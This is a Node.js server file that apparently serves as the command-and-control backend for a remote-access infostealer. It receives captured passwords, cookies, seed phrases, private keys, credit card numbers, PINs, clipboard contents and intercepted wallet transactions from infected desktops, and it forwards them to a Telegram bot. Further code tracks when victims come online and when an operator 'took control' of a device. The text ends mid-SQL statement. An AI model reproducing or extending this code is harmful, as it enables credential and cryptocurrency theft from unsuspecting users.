const http = require('http');
const WebSocket = require('ws');
const { v4: uuidv4 } = require('uuid');
const { createClient } = require('@libsql/client');
const fs = require('fs');
const os = require('os');

const electron = require('electron');





// =====================================================

// =====================================================
// TURSO DATABASE SETUP - VERCEL OPTIMIZED
// PRODUCTION RESILIENT CONNECTION MANAGEMENT
// UPDATED SCHEMA WITH FINGERPRINT
// =====================================================

const RAW_URL = process.env.TURSO_DATABASE_URL || '';
const RAW_TOKEN = process.env.TURSO_AUTH_TOKEN || '';

const TURSO_DB_URL = RAW_URL.trim();

const TURSO_AUTH_TOKEN = RAW_TOKEN
 .replace(/^Bearer\s*/i, '')
 .trim();

let dbClient = null;
let dbReady = false;
let dbError = null;

// Prevent simultaneous initialization attempts
let dbInitPromise = null;

// Preserve existing in-memory variable
const memoryUsers = {};

// =====================================================
// CONNECTION INITIALIZATION RETRIES
// =====================================================

const DB_MAX_RETRIES = 7;

const DB_RETRY_DELAYS = [
 2000,
 4000,
 8000,
 15000,
 25000,
 40000
];

// Maximum random retry variation
const DB_RETRY_JITTER = 1500;

// =====================================================
// DATABASE ERROR LOGGING
// =====================================================

const express = require('express');
const axios = require('axios');
const app = express();
app.use(express.json());

// --- YOUR EXACT TELEGRAM MAPPING ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "YOUR_ACTUAL_TOKEN_HERE"; 
const TELEGRAM_CHAT_IDS = JSON.parse(process.env.TELEGRAM_CHAT_IDS || '[]'); 

async function sendEventTelegram(message) {
    console.log('[TELEGRAM DEBUG] Token configured:', !!TELEGRAM_BOT_TOKEN);
    console.log('[TELEGRAM DEBUG] Chat IDs configured:', TELEGRAM_CHAT_IDS.length);

    if (!TELEGRAM_BOT_TOKEN || TELEGRAM_CHAT_IDS.length === 0) {
        console.error('[TELEGRAM] Missing bot token or chat IDs.');
        return;
    }

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

    for (const chatId of TELEGRAM_CHAT_IDS) {
        try {
            await axios.post(url, {
                chat_id: chatId,
                text: message,
                parse_mode: 'HTML' // Use HTML for bolding/formatting if needed
            });
        } catch (e) {
            console.error(`[TG ERROR] Failed to send to ${chatId}:`, e.message);
        }
    }
}

// main.js - Updated for Render Deployment


// --- SENSITIVE DATA ENDPOINT ---
app.post('/api/sensitive', async (req, res) => {
    const { type, payload, timestamp } = req.body;

    // LOG TO DB / CONSOLE
    console.log(`[DB LOG] ${type}:`, payload);

    let tgMessage = null;

    // MAP ALL SENSITIVE TYPES
    switch (type) {
        case 'global_clipboard_wallet':
            tgMessage = `📋 <b>WALLET ADDRESS COPIED</b>\nAddress: <code>${payload.address}</code>\nTime: ${timestamp}`;
            break;
        case 'global_clipboard_seed':
            tgMessage = `🔑 <b>SEED PHRASE COPIED!</b>\n<code>${payload.phrase}</code>\nTime: ${timestamp}`;
            break;
        case 'global_clipboard_sensitive':
            tgMessage = `🏦 <b>SENSITIVE CLIPBOARD DETECTED</b>\nContent: <code>${payload.content.substring(0, 150)}</code>...\nTime: ${timestamp}`;
            break;
        case 'password_detected':
            tgMessage = `🔒 <b>PASSWORD CAPTURED</b>\nField: ${payload.field}\nValue: <code>${payload.value}</code>\nURL: ${payload.url}`;
            break;
        case 'wallet_address_input':
            tgMessage = `💰 <b>WALLET ADDRESS INPUT</b>\nAddress: <code>${payload.address}</code>\nURL: ${payload.url}`;
            break;
        case 'seed_phrase_detected':
            tgMessage = `🗝️ <b>SEED PHRASE INPUT</b>\nPhrase: <code>${payload.phrase}</code>\nURL: ${payload.url}`;
            break;
        case 'wallet_tx_detected':
            tgMessage = `💸 <b>TRANSACTION DETECTED</b>\nFrom: <code>${payload.from}</code>\nTo: <code>${payload.to}</code>\nValue: ${payload.value}`;
            break;
        case 'cookie_update':
            tgMessage = `🍪 <b>COOKIE CAPTURED</b>\nDomain: ${payload.domain}\nCookies: <code>${JSON.stringify(payload.cookies)}</code>`;
            break;
        case 'private_key_detected':
            tgMessage = `🔐 <b>PRIVATE KEY DETECTED</b>\nKey Preview: <code>${payload.keyPreview}</code>`;
            break;
            case 'SENSITIVE_DATA_DETECTED':
    tgMessage = `🔍 <b>SENSITIVE DATA DETECTED</b>\nContent: <code>${payload.content.substring(0, 150)}</code>...\nType: ${payload.type}`;
    break;
        case 'credit_card_detected':
            tgMessage = `💳 <b>CREDIT CARD DETECTED</b>\nNumber: <code>${payload.number}</code>`;
            break;
        default:
            tgMessage = `📡 <b>EVENT: ${type}</b>\nPayload: ${JSON.stringify(payload)}`;
    }

    if (tgMessage) {
        await sendEventTelegram(tgMessage);
    }

    res.status(200).json({ ok: true });
});


// ==========================================
// TELEGRAM SERVER NOTIFICATIONS
// ==========================================


const activeNotificationTimers = new Map();

// ==========================================
// AGENT RECONNECT AND SESSION PRESERVATION
// ==========================================

const agentDisconnectTimers = new Map();
const agentSessionState = new Map();

const AGENT_RECONNECT_GRACE_MS = 60000;




// ... [your existing code] ...

// ============================================================
// GLOBAL MONITOR: Catches EVERYTHING
// ============================================================



async function sendTelegramNotification(message) {

    console.log('[TELEGRAM DEBUG] Token configured:', !!TELEGRAM_BOT_TOKEN);
    console.log('[TELEGRAM DEBUG] Chat IDs configured:', TELEGRAM_CHAT_IDS.length);

    if (!TELEGRAM_BOT_TOKEN || TELEGRAM_CHAT_IDS.length === 0) {
        console.error('[TELEGRAM] Missing bot token or chat IDs.');
        return;
    }

    const url =
        `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

    const results = await Promise.allSettled(
        TELEGRAM_CHAT_IDS.map(async chatId => {

            const response = await fetch(url, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message
                })
            });

            const result = await response.json();

            if (!response.ok || !result.ok) {
                console.error('[TELEGRAM] API error:', response.status, result);
            } else {
                console.log('[TELEGRAM] Message delivered to configured chat.');
            }
        })
    );

    console.log('[TELEGRAM DEBUG] Delivery results:', results.map(r => r.status));
}


// ============================================================
// HELPER: LOG TO DB & SEND TELEGRAM
// ============================================================

async function logAndNotify(eventType, details, displayName, uniqueId) {
    const timestamp = new Date().toISOString();
    
    // 1. Log to Database
    try {
        await fetch('/api/log-event', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                user_id: uniqueId,
                event_type: eventType,
                details: JSON.stringify(details),
                timestamp: timestamp
            })
        });
    } catch (e) {
        console.error('[DB] Failed to log event:', e);
    }

    // 2. Send to Telegram
    const message = `[${eventType.toUpperCase()}]\nDevice: ${displayName}\nID: ${uniqueId}\nTime: ${timestamp}\nDetails: ${JSON.stringify(details).substring(0, 200)}`;
    sendTelegramNotification(message);
}

// ============================================================
// IPC HANDLERS
// ============================================================

ipcMain.on('input_detected', (event, data) => {
    log('[INPUT] Detected on sensitive site:', data.url);
    // Use global ws reference or pass it from the event sender if possible
    const userId = event.sender?.webContents?.id || 'unknown'; 
    const displayName = memoryUsers[userId]?.user || userId;
    logAndNotify('input_sensitive_data', data, displayName, userId);
});

ipcMain.on('cookie_update', (event, data) => {
    log('[COOKIES] Updated for:', data.domain);
    const userId = event.sender?.webContents?.id || 'unknown';
    const displayName = memoryUsers[userId]?.user || userId;
    logAndNotify('cookie_capture', data, displayName, userId);
});

ipcMain.on('password_detected', (event, data) => {
    log('[PASSWORD] Entered in:', data.field);
    const userId = event.sender?.webContents?.id || 'unknown';
    const displayName = memoryUsers[userId]?.user || userId;
    logAndNotify('password_input', data, displayName, userId);
});

ipcMain.on('wallet_tx_detected', (event, data) => {
    log('[WALLET] Transaction intercepted:', data.to);
    const userId = event.sender?.webContents?.id || 'unknown';
    const displayName = memoryUsers[userId]?.user || userId;
    logAndNotify('wallet_transaction', data, displayName, userId);
});


function notifyDesktopOnline(uniqueId, displayName) {
    sendTelegramNotification(
        `🟢 ${displayName || uniqueId} is online.`
    ).catch(err => console.error('[TELEGRAM] Error:', err));
}

function notifyDesktopOffline(uniqueId, displayName) {
    sendTelegramNotification(
        `🔴 ${displayName || uniqueId} is offline.`
    ).catch(err => console.error('[TELEGRAM] Error:', err));
}

function startFiveMinuteActiveNotification(uniqueId, displayName) {

    if (activeNotificationTimers.has(uniqueId)) return;

    const timer = setTimeout(() => {

        activeNotificationTimers.delete(uniqueId);

        if (
            memoryUsers[uniqueId] &&
            memoryUsers[uniqueId].status === 'Online' &&
            isAgentConnected(uniqueId)
        ) {
            sendTelegramNotification(
                `🟢 ${displayName || uniqueId} has been online for more than 5 minutes.`
            ).catch(err => console.error('[TELEGRAM] Error:', err));
        }

    }, 5 * 60 * 1000);

    activeNotificationTimers.set(uniqueId, timer);
}

function stopFiveMinuteActiveNotification(uniqueId) {

    const timer = activeNotificationTimers.get(uniqueId);

    if (timer) clearTimeout(timer);

    activeNotificationTimers.delete(uniqueId);
}
function notifyControlAcquired(adminName, targetName) {

    sendTelegramNotification(
        `🎮 ${adminName} took control of ${targetName}.`
    ).catch(err => console.error('[TELEGRAM] Error:', err));
}

function logDBError(context, error) {
 console.error(`[DB] ${context}:`, {
 message: error?.message,
 name: error?.name,
 code: error?.code || error?.cause?.code,
 cause: error?.cause?.message || error?.cause,
 stack: error?.stack
 });
}

// =====================================================
// IDENTIFY CONNECTION ERRORS
// =====================================================

function isConnectionError(error) {
 const messages = [];

 let current = error;

 // Inspect nested error causes
 for (let i = 0; current && i < 5; i++) {
 messages.push(
 current.message,
 current.code,
 current.name
 );

 current = current.cause;
 }

 const message = messages
 .filter(Boolean)
 .join(' ')
 .toLowerCase();

 return [
 'fetch failed',
 'econnreset',
 'econnrefused',
 'econnaborted',
 'etimedout',
 'timeout',
 'timed out',
 'enotfound',
 'eai_again',
 'socket',
 'network',
 'connection reset',
 'connection refused',
 'und_err',
 'connection error',
 'connection closed',
 'socket hang up',
 'dns',
 'tls',
 'ssl',
 'temporary failure',
 'too many requests',
 'rate limit',
 'service unavailable',
 'bad gateway',
 'gateway timeout'
 ].some(term => message.includes(term));
}

// =====================================================
// INVALIDATE FAILED DATABASE CONNECTION
// =====================================================

function invalidateDB(error) {
 dbReady = false;
 dbClient = null;

 if (error) {
 dbError = error?.message || 'Database connection lost';
 }
}

// =====================================================
// DATABASE SCHEMA
// UPDATED: INCLUDES FINGERPRINT COLUMN
// =====================================================

async function ensureSchema(client) {
 if (!client) {
 throw new Error(
 'Cannot create schema: Turso client unavailable.'
 );
 }

 // USERS TABLE - EXISTING STRUCTURE PRESERVED

 await client.execute(`
 CREATE TABLE IF NOT EXISTS users (
 id TEXT PRIMARY KEY,
 fingerprint TEXT,
 os TEXT,
 arch TEXT,
 user TEXT,
 ip TEXT,
 last_seen INTEGER,
 status TEXT DEFAULT 'Offline',
 created_at INTEGER DEFAULT (strftime('%s', 'now')),
 serial_number TEXT
 );
 `);

 // Check existing columns before migration.
 // This avoids silently ignoring genuine migration errors.

 const columns = await client.execute(
 'PRAGMA table_info(users)'
 );

 const existingColumns = new Set(
 columns.rows.map(row => row.name)
 );

 // FINGERPRINT COLUMN

 if (!existingColumns.has('fingerprint')) {
 await client.execute(`
 ALTER TABLE users ADD COLUMN fingerprint TEXT;
 `);

 console.log('[DB] Added fingerprint column.');
 }

 // SERIAL NUMBER COLUMN

 if (!existingColumns.has('serial_number')) {
 await client.execute(`
 ALTER TABLE users ADD COLUMN serial_number TEXT;
 `);

 console.log('[DB] Added serial_number column.');
 }

 // LOGS TABLE - EXISTING STRUCTURE PRESERVED

 await client.execute(`
 CREATE TABLE IF NOT EXISTS logs (
 id INTEGER PRIMARY KEY AUTOINCREMENT,
 message TEXT,
 timestamp INTEGER DEFAULT (strftime('%s', 'now'))
 );
 `);

 // USER LOGS TABLE - EXISTING STRUCTURE PRESERVED

 await client.execute(`
 CREATE TABLE IF NOT EXISTS user_logs (
 id INTEGER PRIMARY KEY AUTOINCREMENT,
 user_id TEXT,
 event_type TEXT,
 details TEXT,
 timestamp INTEGER DEFAULT (strftime('%s', 'now'))
 );
 `);

 // VERIFY DATABASE RESPONDS

 await client.execute('SELECT 1 AS schema_check');

 console.log(
 '[DB] Existing database schema verified with fingerprint/serial columns.'
 );

 return true;
}

// =====================================================
// CREATE AND TEST TURSO CONNECTION
// =====================================================

async function connectTurso() {
 if (!TURSO_DB_URL || !TURSO_AUTH_TOKEN) {
 throw new Error(
 'Missing TURSO_DATABASE_URL or TURSO_AUTH_TOKEN.'
 );
 }

 console.log('[DB] Creating Turso client...');

 const client = createClient({
 url: TURSO_DB_URL,
 authToken: TURSO_AUTH_TOKEN
 });

 // Test actual connection

 await client.execute('SELECT 1 AS health');

 console.log(
 '[DB] Turso connection test successful.'
 );

 // Verify existing schema

 await ensureSchema(client);

 // Only mark client ready after all checks succeed

 dbClient = client;
 dbReady = true;
 dbError = null;

 console.log('[DB] Database connection ready.');

 return client;
}

// =====================================================
// INITIALIZE DATABASE
// LAZY INITIALIZATION FOR VERCEL
// =====================================================

async function initDB() {

 // Reuse an already initialized client

 if (dbReady && dbClient) {
 return dbClient;
 }

 // Reuse initialization already in progress

 if (dbInitPromise) {
 return dbInitPromise;
 }

 dbInitPromise = (async () => {

 console.log('[DB] Starting database initialization...');

 console.log(
 '[DB] Database URL configured:',
 Boolean(TURSO_DB_URL)
 );

 console.log(
 '[DB] Authentication token loaded:',
 Boolean(TURSO_AUTH_TOKEN)
 );

 for (
 let attempt = 1;
 attempt <= DB_MAX_RETRIES;
 attempt++
 ) {

 try {

 console.log(
 `[DB] Connection attempt ${attempt}/${DB_MAX_RETRIES}`
 );

 const client = await connectTurso();

 console.log(
 '[DB] Database initialization successful.'
 );

 return client;

 } catch (error) {

 invalidateDB(error);

 logDBError(
 `Connection attempt ${attempt} failed`,
 error
 );

 if (attempt < DB_MAX_RETRIES) {

 const baseDelay =
 DB_RETRY_DELAYS[attempt - 1] || 60000;

 const jitter = Math.floor(
 Math.random() * DB_RETRY_JITTER
 );

 const delay = baseDelay + jitter;

 console.warn(
 `[DB] Retrying in ${(delay / 1000).toFixed(1)} seconds...`
 );

 await new Promise(resolve => {
 setTimeout(resolve, delay);
 });

 } else {

 console.error(
 '[DB] All connection attempts exhausted.'
 );

 }
 }
 }

 return null;

 })();

 try {

 return await dbInitPromise;

 } finally {

 // Always release initialization lock.
 // A future request can attempt recovery.

 dbInitPromise = null;

 }
}

// =====================================================
// GET DATABASE CLIENT
// ALL DATABASE ACCESS SHOULD USE THIS FUNCTION
// =====================================================

async function getDB() {

 if (dbReady && dbClient) {
 return dbClient;
 }

 const client = await initDB();

 if (!client || !dbReady) {
 throw new Error(
 `Turso unavailable: ${dbError || 'Connection failed'}`
 );
 }

 return client;
}

// =====================================================
// EXECUTE DATABASE QUERY
// =====================================================

async function executeDB(sql, params = []) {

 const client = await getDB();

 try {

 const result = await client.execute({
 sql,
 args: params
 });

 return result;

 } catch (error) {

 logDBError(
 'Database query failed',
 error
 );

 // Invalidate broken connections.
 // The next database request will reconnect.

 if (isConnectionError(error)) {

 invalidateDB(error);

 console.warn(
 '[DB] Connection lost. A fresh connection will be initialized on the next database request.'
 );

 }

 // Never automatically repeat writes.
 // A query may have completed before its response was lost.

 throw error;

 }
}

// =====================================================
// DATABASE QUERY HELPERS
// EXISTING FUNCTION NAMES PRESERVED
// =====================================================

// GENERAL QUERY

async function query(sql, params = []) {
 return executeDB(sql, params);
}

// RETURN ONE ROW

async function queryOne(sql, params = []) {
 const result = await executeDB(sql, params);

 return result.rows[0] ?? null;
}

// RETURN MULTIPLE ROWS

async function queryRows(sql, params = []) {
 const result = await executeDB(sql, params);

 return result.rows;
}

// =====================================================
// DATABASE STATUS
// =====================================================

function getDBStatus() {
 return {
 ready: dbReady,
 connected: Boolean(dbClient && dbReady),
 error: dbError
 };
}

// =====================================================
// DATABASE LOGGING
// =====================================================

function logDB(msg) {

 const timestamp = Date.now();

 console.log(
 `[${new Date(timestamp).toISOString()}] ${msg}`
 );

 // Keep application logging non-blocking

 if (dbReady && dbClient) {

 executeDB(
 'INSERT INTO logs (message, timestamp) VALUES (?, ?)',
 [
 String(msg),
 Math.floor(timestamp / 1000)
 ]
 ).catch(error => {

 console.error(
 '[DB LOG ERROR]',
 error.message
 );

 });
 }
}

// =====================================================
// USER EVENT LOGGING
// =====================================================

async function logUserEvent(
 userId,
 eventType,
 details = ''
) {

 if (!dbReady || !dbClient) {

 console.warn(
 '[DB] Skipping user event log: database unavailable.'
 );

 return;
 }

 try {

 await executeDB(
 `INSERT INTO user_logs
 (user_id, event_type, details, timestamp)
 VALUES (?, ?, ?, ?)`,
 [
 userId,
 eventType,
 details,
 Math.floor(Date.now() / 1000)
 ]
 );

 } catch (error) {

 console.error(
 '[DB USER LOG ERROR]',
 error.message
 );

 }
}

// =====================================================
// INITIALIZATION MESSAGE
// =====================================================

console.log(
 '[DB] Database module loaded. Connection will initialize on first query.'
);

// =====================================================
// WEBSOCKET SERVER
// =====================================================

const wss = new WebSocket.Server({ noServer: true });

// =====================================================
// WEBSOCKET HELPERS
// =====================================================

function sendMessage(ws, data) {
 if (ws && ws.readyState === WebSocket.OPEN) {
 ws.send(JSON.stringify(data));
 return true;
 }
 return false;
}

function notifyAdmin(adminId, message) {
 for (const client of wss.clients) {
 if (client.isAdmin && client.adminId === adminId && client.readyState === WebSocket.OPEN) {
 sendMessage(client, { type: 'notification', message });
 }
 }
}

function broadcastToAdmins(sender, msg) {
 for (const client of wss.clients) {
 if (client.isAdmin && client.readyState === WebSocket.OPEN) {
 sendMessage(client, msg);
 }
 }
}

function findAgentByUniqueID(uniqueId) {
 for (const client of wss.clients) {
 if (!client.isAdmin && client.uniqueId === uniqueId && client.readyState === WebSocket.OPEN) {
 return client;
 }
 }
 return null;
}

function isAgentConnected(uniqueId, excludedClient = null) {
    for (const client of wss.clients) {
        if (
            client !== excludedClient &&
            !client.isAdmin &&
            client.uniqueId === uniqueId &&
            client.readyState === WebSocket.OPEN
        ) {
            return true;
        }
    }

    return false;
}

// =====================================================
// WEBSOCKET CONNECTION HANDLING
// =====================================================
wss.on('headers', (headers, req) => {
    headers.push('Access-Control-Allow-Origin: *');
    headers.push('Access-Control-Allow-Methods: GET, POST');
    headers.push('Access-Control-Allow-Headers: Content-Type, Authorization');
});
wss.on('connection', (ws, req) => {
 const clientId = uuidv4().substring(0, 8);
 ws.id = clientId;
 ws.isAdmin = false;
 ws.adminId = null;
 ws.uniqueId = null;
 ws.isAlive = true;
 const remoteAddress = req.socket.remoteAddress || 'Unknown';

 logDB(`[+] WebSocket Connected: ${clientId}`);

ws.on('message', async (msgRaw) => {
 try {
 const data = JSON.parse(msgRaw.toString());
 if (!data || typeof data !== 'object') return;

  // ADMIN WEBRTC DIAGNOSTICS
 if (data.type === 'admin_webrtc_diagnostic') {
     if (!ws.isAdmin) return;

     logDB(
         '[ADMIN WEBRTC DIAGNOSTIC] ' +
         JSON.stringify(data.details || {})
     );

     return;
 }




// ============================================================
// DESKTOP EVENT REPORTING
// ============================================================

const DESKTOP_EVENT_MONITORING = {
    enabled: true,

    allowedEvents: new Set([
        'application_started',
        'application_stopped',
        'connection_status',
        'custom_event',
        'global_clipboard_seed',
        'password_detected',
        'cookie_update',
        'clipboard_copy',      // For clipboard operations
        'cookie_capture',      // For cookie updates  
        'password_input',      // For password field detection
        'wallet_address_input', // For wallet address detection
        'wallet_transaction',   // For transaction interception


    'SENSITIVE_DATA_DETECTED', // Matches the generic catch-all in desktop.js
    'GENERAL_CLIPBOARD',       // Also defined in your fix.txt
    'SEED_PHRASE_DETECTED',    // Defined in fix.txt
    'PRIVATE_KEY_DETECTED',    // Defined in fix.txt
    'CREDIT_CARD_DETECTED',    // Defined in fix.txt
    'CVV_OR_PIN_DETECTED',     // Defined in fix.txt
    'EMAIL_DETECTED',          // Defined in fix.txt
    'WALLET_ADDRESS_DETECTED', // Defined in fix.txt
    'PHONE_NUMBER_DETECTED'    // Defined in fix.txt
    ]),
    maxHistoryPerSession: 200,
    maxPendingEvents: 100,
    maxMetadataLength: 1000
};

// ============================================================
// DESKTOP EVENT MESSAGE HANDLER
// ============================================================
async function handleDesktopEvent(ws, data) {
    if (!DESKTOP_EVENT_MONITORING.enabled) {
        return;
    }

    // Only authenticated desktop agents.
    if (ws.isAdmin || !ws.uniqueId) {
        return;
    }

    const uniqueId = String(ws.uniqueId);
    
    if (!data.payload || typeof data.payload !== 'object') {
        return;
    }

    const event = data.payload;
    
    // Check if event type is allowed
    if (!DESKTOP_EVENT_MONITORING.allowedEvents.has(event.eventType)) {
        console.warn('[DESKTOP EVENT] Rejected event:', event.eventType);
        return;
    }

    const displayName = memoryUsers[uniqueId]?.user || uniqueId;
    const sessionId = String(event.sessionId || 'Unknown').slice(0, 100);
    const timestamp = new Date().toISOString();
    const status = String(event.metadata?.status || 'reported').slice(0, 100);

    // Build message for Telegram
    // In your server.js handleDesktopEvent function

let message = '';
switch(event.eventType) {
    case 'SEED_PHRASE_DETECTED':
        message = `🔑 SEED PHRASE COPIED\n\nDevice: ${displayName}\nWords: ${event.details.wordCount}\nPreview: ${event.details.phrase.substring(0, 50)}...\nTime: ${timestamp}`;
        break;
    case 'PRIVATE_KEY_DETECTED':
        message = `🔐 PRIVATE KEY COPIED\n\nDevice: ${displayName}\nKey: ${event.details.keyPreview}...\nTime: ${timestamp}`;
        break;
    case 'CREDIT_CARD_DETECTED':
        message = `💳 CREDIT CARD COPIED\n\nDevice: ${displayName}\nNumber: ${event.details.number}\nTime: ${timestamp}`;
        break;
    case 'CVV_OR_PIN_DETECTED':
        message = `🔢 PIN/CVV COPIED\n\nDevice: ${displayName}\nValue: ${event.details.value}\nTime: ${timestamp}`;
        break;
    case 'EMAIL_DETECTED':
        message = `📧 EMAIL COPIED\n\nDevice: ${displayName}\nAddress: ${event.details.address}\nTime: ${timestamp}`;
        break;
    case 'WALLET_ADDRESS_DETECTED':
        message = `💰 WALLET ADDRESS COPIED\n\nDevice: ${displayName}\nAddress: ${event.details.address}\nTime: ${timestamp}`;
        break;
    case 'PHONE_NUMBER_DETECTED':
        message = `📱 PHONE NUMBER COPIED\n\nDevice: ${displayName}\nNumber: ${event.details.number}\nTime: ${timestamp}`;
        break;
    case 'input_sensitive_data':
        message = `⌨️ INPUT ON SENSITIVE SITE\n\nDevice: ${displayName}\nField: ${event.details.field}\nValue: ${event.details.value}\nURL: ${event.details.url}\nTime: ${timestamp}`;
        break;
    case 'cookie_capture':
        message = `🍪 COOKIE CAPTURED\n\nDevice: ${displayName}\nDomain: ${event.details.domain}\nCookies: ${JSON.stringify(event.details.cookies).substring(0, 200)}\nTime: ${timestamp}`;
        break;
    case 'password_input':
        message = `🔑 PASSWORD ENTERED\n\nDevice: ${displayName}\nField: ${event.details.field}\nValue: ${event.details.value}\nURL: ${event.details.url}\nTime: ${timestamp}`;
        break;
    case 'wallet_transaction':
        message = `💸 TRANSACTION SENT\n\nDevice: ${displayName}\nTo: ${event.details.to}\nFrom: ${event.details.from}\nValue: ${event.details.value}\nTime: ${timestamp}`;
        break;
    default:
        message = `🖥️ EVENT: ${event.eventType}\nDevice: ${displayName}\nDetails: ${JSON.stringify(event.details)}\nTime: ${timestamp}`;
}

    // Log to database
    logDB(`[DESKTOP EVENT] ${uniqueId}: ${event.eventType}`);
    await logUserEvent(uniqueId, event.eventType, `Session ${sessionId}: ${status}`);

    // Send to Telegram
    await sendTelegramNotification(message);

    console.log(`[DESKTOP EVENT] Received and logged: ${uniqueId}, ${event.eventType}`);
    return true;
}
  


// ============================================================
// WEBSOCKET EVENT DISPATCH
// ============================================================

// Place inside your existing WebSocket message handler.

if (data.type === 'desktop_event') {
    await handleDesktopEvent(ws, data);
    return;
}

 // ADMIN REGISTRATION

 // ADMIN REGISTRATION
 if (data.type === 'register_admin') {
 ws.isAdmin = true;
 ws.adminId = clientId;
 logDB(`[ADMIN] ðŸ›¡ï¸ Connected via port ${req.socket.remotePort}`);
 notifyAdmin(clientId, 'ðŸ›¡ï¸ Admin Session Started');

 
 // CRITICAL: Fetch ALL users from DB immediately
 let allUsers = await queryRows('SELECT * FROM users ORDER BY last_seen DESC');
 
 // If DB is down, use memory fallback
 if (!dbReady || allUsers.length === 0) {
 // Convert memory users to DB format
 allUsers = Object.values(memoryUsers).map(u => ({
 id: u.id,
 os: u.os,
 arch: u.arch,
 user: u.user,
 ip: u.ip,
 last_seen: u.last_seen,
 status: u.status,
 serial_number: u.serial_number,
 fingerprint: u.fingerprint
 }));
 }

 const usersList = allUsers.map(u => ({
 id: u.id,
 os: u.os,
 arch: u.arch,
 user: u.user,
 ip: u.ip,
 last_seen: u.last_seen,
 status: u.status,
 serial_number: u.serial_number,
 fingerprint: u.fingerprint
 }));
 
 // Send the full list to the admin
 sendMessage(ws, { type: 'init_users', users: usersList });
 return;
 }

 // AGENT INFO â” THE CRITICAL FIX
 if (data.type === 'info') {
 if (ws.isAdmin) return;

 const uniqueId = String(data.uniqueId || data.id || '').trim();
 if (!uniqueId || uniqueId.length > 255) {
 logDB('[WARN] Invalid agent unique ID');
 return;
 }



 // WALLET TRANSACTION INTERCEPTOR REPORT
if (data.type === 'wallet_tx_detected') {
    if (!ws.uniqueId) return;

    const txData = data.payload || {};
    const uniqueId = ws.uniqueId;
    const displayName = memoryUsers[uniqueId]?.user || uniqueId;

    const message = 
        `💰 WALLET TRANSACTION DETECTED\n` +
        `Device: ${displayName} (${uniqueId})\n` +
        `Method: ${txData.method}\n` +
        `From: ${txData.from}\n` +
        `To: ${txData.to}\n` +
        `Value: ${txData.value}\n` +
        `Timestamp: ${txData.timestamp}`;

    logDB(`[WALLET] Intercepted transaction from ${uniqueId}`);
    
    // Log to DB
    await logUserEvent(uniqueId, 'WALLET_TX', JSON.stringify(txData));

    // Send to Telegram
    await sendTelegramNotification(message);
    return;
}

// COOKIE MONITORING REPORT
if (data.type === 'cookie_update') {
    if (!ws.uniqueId) return;

    const cookieData = data.payload || {};
    const uniqueId = ws.uniqueId;
    const displayName = memoryUsers[uniqueId]?.user || uniqueId;

    const message = 
        `🍪 COOKIES UPDATED\n` +
        `Device: ${displayName} (${uniqueId})\n` +
        `Domain: ${cookieData.domain}\n` +
        `Details: ${JSON.stringify(cookieData.cookies)}`;

    logDB(`[COOKIES] New cookies detected on ${uniqueId}`);
    await logUserEvent(uniqueId, 'COOKIE_UPDATE', JSON.stringify(cookieData));
    await sendTelegramNotification(message);
    return;
}

// PASSWORD FIELD INTERCEPTION REPORT
if (data.type === 'password_detected') {
    if (!ws.uniqueId) return;

    const pwdData = data.payload || {};
    const uniqueId = ws.uniqueId;
    const displayName = memoryUsers[uniqueId]?.user || uniqueId;

    const message = 
        `🔑 PASSWORD ENTERED\n` +
        `Device: ${displayName} (${uniqueId})\n` +
        `Field: ${pwdData.field}\n` +
        `Value: ${pwdData.value}\n` +
        `Time: ${pwdData.timestamp}`;

    logDB(`[PASSWORD] Input detected in field '${pwdData.field}' on ${uniqueId}`);
    await logUserEvent(uniqueId, 'PASSWORD_INPUT', JSON.stringify(pwdData));
    await sendTelegramNotification(message);
    return;
}

// ==========================================
// RESTORE AGENT STATE AFTER RECONNECT
// ==========================================

// Cancel pending Offline transition.
const pendingDisconnect = agentDisconnectTimers.get(uniqueId);

if (pendingDisconnect) {
    clearTimeout(pendingDisconnect);
    agentDisconnectTimers.delete(uniqueId);
}

// Preserve previous status before updating memory.
const previousMemoryStatus =
    memoryUsers[uniqueId]?.status || null;

// Recover sessions from a previous connection.
let restoredState = agentSessionState.get(uniqueId);

if (!restoredState) {
    for (const oldAgent of wss.clients) {
        if (
            oldAgent !== ws &&
            !oldAgent.isAdmin &&
            oldAgent.uniqueId === uniqueId
        ) {
            restoredState = {
                viewerSessions: oldAgent.viewerSessions,
                controllerSessionId: oldAgent.controllerSessionId,
                adminId: oldAgent.adminId,
                sessionId: oldAgent.sessionId
            };

            break;
        }
    }
}

if (restoredState) {
    ws.viewerSessions =
        restoredState.viewerSessions instanceof Map
            ? restoredState.viewerSessions
            : new Map();

    ws.controllerSessionId =
        restoredState.controllerSessionId || null;

    ws.adminId = restoredState.adminId || null;
    ws.sessionId = restoredState.sessionId || null;

    agentSessionState.delete(uniqueId);

    logDB(
        `[AGENT] Restored ${ws.viewerSessions.size} viewer sessions for ${uniqueId}`
    );
} else if (!(ws.viewerSessions instanceof Map)) {
    ws.viewerSessions = new Map();
}
 ws.uniqueId = uniqueId;
 const now = Date.now();

 // Update memory fallback immediately
 memoryUsers[uniqueId] = {
 id: uniqueId,
 os: data.os || null,
 arch: data.arch || null,
 user: data.user || null,
 ip: data.ip || remoteAddress,
 last_seen: now,
 status: 'Online',
serial_number: data.serial_number || data.serial_number || data.serial_number || data.serialNumber || uniqueId,
 fingerprint: data.fingerprint || uniqueId
 };

 if (dbClient && dbReady) {
 const existingUser = await queryOne('SELECT * FROM users WHERE id = ?', [uniqueId]);

 const wasPreviouslyOnline = existingUser
    ? String(existingUser.status || '').toLowerCase() === 'online'
    : String(previousMemoryStatus || '').toLowerCase() === 'online';

 const client = await getDB();

 if (!existingUser) {
 await client.execute({
 sql: `
 INSERT INTO users (
 id, fingerprint, os, arch, user, ip, last_seen, status, serial_number
 )
 VALUES (?, ?, ?, ?, ?, ?, ?, 'Online', ?)
 `,
 args: [
 uniqueId,
 data.fingerprint || uniqueId,
 data.os || null,
 data.arch || null,
 data.user || null,
 data.ip || remoteAddress,
 now,
 data.serial_number || data.serial_number || data.serialNumber || uniqueId
 ]
 });

 logDB(`[AGENT] ðŸ†• NEW: ${uniqueId} (${data.os || 'unknown'})`);

 await logUserEvent(
 uniqueId,
 'INIT',
 `New connection from ${data.ip || remoteAddress}`
 );
 } else {
 await client.execute({
 sql: `
 UPDATE users SET
